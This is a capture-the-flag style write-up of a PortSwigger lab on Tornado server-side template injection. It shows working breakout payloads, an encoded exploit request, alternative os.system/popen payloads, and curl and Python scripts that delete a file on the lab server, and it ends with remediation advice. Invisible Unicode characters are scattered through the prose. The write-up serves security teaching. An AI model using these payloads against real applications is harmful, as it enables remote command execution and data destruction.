# Lab 2 — Basic Server-Side Template Injection (Code Context)

| | |
|---|---|
| **Platform** | PortSwigger Web Security Academy |
| **Difficulty** | PRACTITIONER |
| **Template engine** | Tornado (Python) |
| **Root cause** | A user-controlled value is inserted **inside** an existing template expression (`{{ ... }}`) instead of being passed in as data |
| **Goal** | Delete `morale.txt` from Carlos's home directory |
| **Credentials** | `wiener:peter` |
| **Injection point** | `POST /my-account/change-blog-post-author-display` → parameter `blog-post-author-display` |

---

## 1. Why "code context" is different

| | Lab 1 — plaintext context | Lab 2 — code context |
|---|---|---|
| Input lands in | Plain template text (`"Message: " + input`) | **Inside** an expression: `{{ <input> }}` |
| Payload needs | Just the expression syntax | Must **close the surrounding expression** first (`}}`), then inject your own |
| Example | `<%= 7*7 %>` | `user.name}}{{7*7}}` |

The app effectively does something like:

```python
template = "{{ " + setting + " }}"      # setting = user.name | user.first_name | user.nickname
```

So whatever you submit is parsed as part of a Tornado expression — Python code — not as a string.︆

---

## 2. Detect the injection

1. Log in as `wiener:peter` and post a comment on a blog post.︂
2. On **My account**,‪ notice the "preferred name" feature (full name / first name / nickname). Changing it issues:

```
POST /my-account/change-blog-post-author-display
blog-post-author-display=user.name
```

3. Send this request to **Burp Repeater** and break out of the expression:

```
blog-post-author-display=user.name}}{{7*7}}
```

4. Reload the page with your comment.︌ The author name now renders as:

```
Peter Wiener49}}
```

The `49` proves Tornado evaluated our injected expression → **SSTI confirmed**.‭

> Why the trailing `}}`?︉ The injected `}}` closes the original `{{`,⁣ `{{7*7}}` is evaluated, and the template's own closing `}}` is left over as literal text.︎

---

## 3. Fingerprint the engine

- `{{ expression }}` evaluates and outputs → **Tornado** (Python).
- Tornado also supports `{% statement %}` blocks (control flow, imports).

Check the Tornado docs: template expressions use double curly braces,︋ statements use `{% %}`.⁢

---

## 4. Exploit

### Step 1 — execute Python

Tornado templates run Python.︄ Use a statement block to import `os`,‍ then an expression to call `os.system()`:

```jinja
{% import os %}
{{os.system('rm /home/carlos/morale.txt')}}
```

### Step 2 — break out of the expression

Inject into `blog-post-author-display`.⁯ **Do not add a trailing `}}`** — the template supplies it:

```
blog-post-author-display=user.name}}{% import os %}{{os.system('rm /home/carlos/morale.txt')
```

Full request (URL-encoded):

```
POST /my-account/change-blog-post-author-display HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: session=YOUR-SESSION
Content-Type: application/x-www-form-urlencoded
Content-Length: ...

blog-post-author-display=user.name}}{%25+import+os+%25}{{os.system('rm%20/home/carlos/morale.txt')
```

Encoding notes:

- `%` → `%25` (so `{%` becomes `{%25`)
- spaces between tokens → `+`
- space **inside the quoted Python string** → `%20` (`+` would be a literal plus inside the string)
- `.` and `/` are fine as-is

### Step 3 — trigger the render

Reload the page containing your comment.︅ The template executes,‌ `os.system()` runs, `morale.txt` is deleted, and the lab is solved.⁬

---

## 5. Alternative payloads

| Payload | Notes |
|---|---|
| `user.name}}{% import os %}{{os.popen('rm /home/carlos/morale.txt').read()}}` | `popen` returns output; `read()` gets stdout |
| `user.name}}{% import os %}{{os.system('id')}}` | Confirm code execution / identity |
| `user.name}}{% import os %}{{os.listdir('/home/carlos')}}` | Directory listing |
| `user.name}}{{7*7}}` | Detection only |
| `{% import os %}{% print(os.system('...')) %}` | Statement form — no output expression needed |

⚠️ Avoid `os.execv`/`os._exit` style calls — they can kill the worker handling your request.⁯

---

## 6. Automation

### curl (session cookie from logging in)

```bash
# Detection
curl -s -X POST \
  -H "Cookie: session=YOUR-SESSION" \
  -d 'blog-post-author-display=user.name}}{{7*7}}' \
  "https://YOUR-LAB-ID.web-security-academy.net/my-account/change-blog-post-author-display"

# Exploit
curl -s -X POST \
  -H "Cookie: session=YOUR-SESSION" \
  --data-urlencode 'blog-post-author-display=user.name}}{% import os %}{{os.system("rm /home/carlos/morale.txt")' \
  "https://YOUR-LAB-ID.web-security-academy.net/my-account/change-blog-post-author-display"
```

### Python (`requests`)

```python
import requests

BASE = "https://YOUR-LAB-ID.web-security-academy.net"
s = requests.Session()

# Log in
s.post(f"{BASE}/login", data={"username": "wiener", "password": "peter"})

# Detection
s.post(f"{BASE}/my-account/change-blog-post-author-display",
       data={"blog-post-author-display": "user.name}}{{7*7}}"})
r = s.get(f"{BASE}/post?postId=1")
print("49 in response:", "49" in r.text)

# Exploit — trailing }} is supplied by the template itself
s.post(f"{BASE}/my-account/change-blog-post-author-display",
       data={"blog-post-author-display":
             "user.name}}{% import os %}{{os.system('rm /home/carlos/morale.txt')"})
r = s.get(f"{BASE}/post?postId=1")
print("Solved:", "Congratulations" in r.text)
```

---

## 7. Why it works

Tornado compiles the template into Python bytecode.⁭ `{{ expr }}` evaluates a Python expression;﻿ `{% stmt %}` executes a Python statement.‎ The app builds the author-name expression by string concatenation:

```python
# Vulnerable
template = "{{ " + user_setting + " }}"        # user_setting = request param

# Safe
template = "{{ user_display_name }}"           # passed via template namespace
```

Because the setting is spliced into the expression,⁡ our `}}` closes the author lookup and the rest of our input is compiled as Python.‌ `{% import os %}` gives us `os`,︊ and `os.system("rm ...")` executes the shell command with the app's privileges.‎

---

## 8. Remediation (defensive takeaway)

- **Never build template code from user input.⁬** Pass the chosen value as a template variable (`user_display_name`) chosen from a strict whitelist (`full_name`,⁬ `first_name`,⁬ `nickname`).⁬
- Validate the parameter against the exact allowed enum — anything else is rejected.⁯
- Prefer logic-less templates (mustache-style) where user input can only ever be data.⁢
- Keep template rendering in a sandbox if user-supplied templates are a genuine requirement.︇
